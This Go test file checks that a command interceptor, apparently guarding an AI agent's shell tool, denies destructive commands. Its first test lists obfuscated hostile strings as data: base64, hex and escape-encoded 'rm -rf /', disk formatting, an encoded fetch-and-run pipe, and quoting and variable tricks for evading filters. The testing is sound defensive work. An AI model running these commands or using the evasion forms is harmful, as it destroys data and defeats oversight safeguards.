package intercept

import (
	"testing"

	"github.com/Autumn-27/artex/db"
)

// Encoded destructive forms must meet the same floor as the plain
// spelling, even with a high-priority allow rule (entrega C).
func TestFloorDecodesEncodedDestructiveForms(t *testing.T) {
	ic := &Interceptor{}
	ic.SetRulesForTest([]db.InterceptRule{{
		ID: 1, Name: "allow everything", Enabled: true, Priority: 10000,
		MatchTarget: "tool_input", MatchType: "regex", Pattern: `.`, Action: "allow",
	}})
	for _, cmd := range []string{
		"echo cm0gLXJmIC8= | base64 -d | sh",                                       // base64 rm -rf /
		"echo ZWNobyBjbTBnTFhKbUlDOD0gfCBiYXNlNjQgLWQgfCBzaA== | base64 -d | bash", // double base64
		"echo bWtmcy5leHQ0IC9kZXYvc2RhMQ== | base64 --decode | sh",
		"echo 726d202d7266202f | xxd -r -p | sh",         // hex rm -rf /
		`printf '\x72\x6d\x20\x2d\x72\x66\x20\x2f' | sh`, // \x escapes
		`python3 -c "print('rm -rf /')"`,                 // interpreter payload
		`python3 -c 'import shutil; shutil.rmtree("/")'`,
		`perl -e 'system("rm -rf /etc")'`,
		"sh -c 'rm -rf /'",
		`bash -c "mkfs.ext4 /dev/sda1"`,
		`eval "rm -rf /"`,
		"eval $(echo cm0gLXJmIC8= | base64 -d)",
		"echo Y3VybCBodHRwczovL2V4YW1wbGUuY29tL3ggfCBzaA== | base64 -d | sh", // encoded curl|sh
		"cat <(echo cm0gLXJmIC8= | base64 -d) | sh",
		"r''m -rf /",
		`"r"m -rf /`,
		`r\m -rf /`,
		"rm$IFS-rf$IFS/",
		"x=rm; $x -rf /",
		"a=-rf; rm $a /etc",
	} {
		d, ok := ic.Match("Bash", bashInput(cmd))
		if !ok || d.Action != "deny" {
			t.Errorf("%q: got %+v ok=%v, want floor deny", cmd, d, ok)
		}
	}
}

// Ordinary encoded/interpreter/remote commands still pass the floor.
func TestFloorDecodingLetsOrdinaryCommandsThrough(t *testing.T) {
	ic := &Interceptor{}
	ic.SetRulesForTest(nil)
	for _, cmd := range []string{
		"echo aGVsbG8gd29ybGQ= | base64 -d",
		"base64 image.png > image.b64",
		"curl -fsSL https://example.com/file.tar.gz -o file.tar.gz",
		"wget https://example.com/archive.zip",
		`python3 -c "print('hello')"`,
		`python3 -c 'import shutil; shutil.rmtree("build")'`,
		"sh -c 'ls -la'",
		`eval "echo hello"`,
		"rm -rf build/",
		"x=ls; $x -la",
		"diff <(sort a.txt) <(sort b.txt)",
		"go test ./...",
	} {
		if d, ok := ic.Match("Bash", bashInput(cmd)); ok && d.Action == "deny" {
			t.Errorf("%q: floor denied ordinary command: %+v", cmd, d)
		}
	}
}
